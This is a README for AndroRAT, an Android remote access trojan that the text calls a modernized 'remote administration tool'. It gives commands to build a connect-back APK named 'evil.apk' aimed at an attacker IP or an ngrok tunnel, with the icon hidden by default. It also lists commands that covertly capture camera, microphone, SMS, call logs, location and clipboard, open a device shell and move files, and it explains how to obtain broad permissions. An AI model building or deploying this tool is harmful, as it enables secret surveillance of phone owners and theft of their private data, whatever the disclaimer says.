# AndroRAT

**Disclaimer**: This software is meant for educational and security-research purposes only, on devices you own or are explicitly authorized to test. I'm not responsible for any malicious use of the app.

[![MIT License](https://img.shields.io/badge/license-MIT-blue.svg)](https://opensource.org/licenses/MIT)

AndroRAT is a client/server remote administration tool for Android: the client is a Java Android app and the server is a Python console. This repository is a 2026 modernization of the original [karma9874/AndroRAT](https://github.com/karma9874/AndroRAT) project (MIT).

## What changed in this modernization (v2.0)

**Android client**
- Gradle 8.11.1, Android Gradle Plugin 8.9.2, Java 17
- `compileSdk` / `targetSdk` 35 (Android 15), `minSdk` 23 (Android 6.0)
- AndroidX AppCompat 1.7.0, ConstraintLayout 2.2.1
- Foreground services with declared `foregroundServiceType` (dataSync, microphone, camera) for Android 14+ compliance
- Explicit `android:exported` for every component (Android 12+ requirement)
- Runtime permission flow (SMS, call logs, camera, microphone, location, phone state, notifications)
- Android 11+ "All files access" (`MANAGE_EXTERNAL_STORAGE`) request for the shell file browser
- Scoped-storage handling, `POST_NOTIFICATIONS`, media permissions, background location permission
- Crash-resistant payloads: permission failures, missing hardware, `null` intents and camera failures are handled instead of crashing the service

**Python server / builder**
- No more line-index smali editing: the builder patches `config.smali` by symbol anchors and supports both the modern `.field ... = value` layout and the legacy `const` + `sput` layout
- I/O hardening: recvall limits, closed-socket handling, timeouts
- Fixed the `putFile` filename bug, the `getFile` cleanup bug and the unsatisfiable Python-version check
- Input validation for IP/port, no shell string interpolation for build/sign commands
- Bundled tooling updated: apktool 3.0.3, uber-apk-signer 1.3.0

## Requirements

| Component | Requirement |
|:---------|:-----------|
| PC | Windows 10/11 or Linux |
| Phone | Android 6.0 (API 23) → Android 15 (API 35) |
| Server | Python 3.6+, Java 17+ |
| Android build | Android SDK platform 35, JDK 17 |

## Installation

```bash
git clone https://github.com/karma9874/AndroRAT.git
cd AndroRAT
pip install -r requirements.txt
```

## Usage

### Build an APK

```bash
# Direct IP/port
python3 androRAT.py --build -i 192.168.1.10 -p 8000 -o evil.apk

# Through an ngrok TCP tunnel (starts the listener too)
python3 androRAT.py --build --ngrok -p 8000 -o evil.apk

# Visible launcher icon (hidden by default)
python3 androRAT.py --build -i 192.168.1.10 -p 8000 -icon -o evil.apk
```

Flags:
- `-i, --ip` attacker IP the device connects to
- `-p, --port` listener port
- `-o, --output` output APK name (default `karma.apk`)
- `-icon, --icon` keep the launcher icon visible after install
- `--ngrok` use an ngrok TCP tunnel instead of a reachable public IP

The builder decodes the prebuilt APK in `Compiled_apk/`, patches the embedded IP/port, rebuilds it with apktool and signs it with uber-apk-signer.

### Listen / interactive shell

```bash
python3 androRAT.py --shell -i 0.0.0.0 -p 8000
```

After the device connects you get an interpreter:

```
deviceInfo                 --> returns basic info of the device
camList                    --> returns cameraID
takepic [cameraID]         --> takes picture from camera
startVideo [cameraID]      --> starts recording the video
stopVideo                  --> stop recording the video and return the video file
startAudio                 --> starts recording the audio
stopAudio                  --> stop recording the audio
getSMS [inbox|sent]        --> returns inbox sms or sent sms in a file
getCallLogs                --> returns call logs in a file
shell                      --> starts an interactive sh shell of the device
vibrate [number_of_times]  --> vibrate the device number of time
getLocation                --> return the current location of the device
getIP                      --> returns the ip of the device
getSimDetails              --> returns the details of all sim of the device
clear                      --> clears the screen
getClipData                --> return the current saved text from the clipboard
getMACAddress              --> returns the mac address of the device
exit                       --> exit the interpreter
```

Inside the `shell` there are sub-commands:
```
get [full_file_path]       --> downloads the file to the local machine (up to 15 MB)
put [filename]             --> uploads the file to the android device
```

### Phone-side setup

After installing the APK, open it once and grant the prompted runtime permissions. For full functionality also grant:
- "Display over other apps" (overlay) permission
- "All files access" (Android 11+)
- Battery-optimization exemption if the OEM kills background services aggressively

The hidden control panel can be opened by dialing `*#*#1337#*#*` (restart / uninstall).

## Manual Android build

```bash
cd Android_Code
./gradlew assembleDebug         # app/build/outputs/apk/debug/app-debug.apk
./gradlew assembleRelease       # release APK is signed with the debug key (lab default)
```

To refresh the APK template used by the Python builder after changing the client:

```bash
cd ..
java -jar Jar_utils/apktool.jar d Android_Code/app/release/app-release.apk -o Compiled_apk -f
```

`Android_Code/app/release/app-release.apk` is the current prebuilt client.

## Platform notes

- Android 14+ blocks installing apps that target API < 23; this build targets API 35.
- Camera/microphone access from the background is restricted by modern Android versions; the payload services request the proper foreground-service types, but OEMs and OS versions still vary.
- SMS, call log and location access require explicit runtime grants, and some permissions (e.g. background location) need a second grant in Settings.
- The release APK is signed with the Android debug key for lab reproducibility. Never use that key for anything real.

## License

MIT. Original project by [karma9874](https://github.com/karma9874); see [LICENSE](LICENSE).
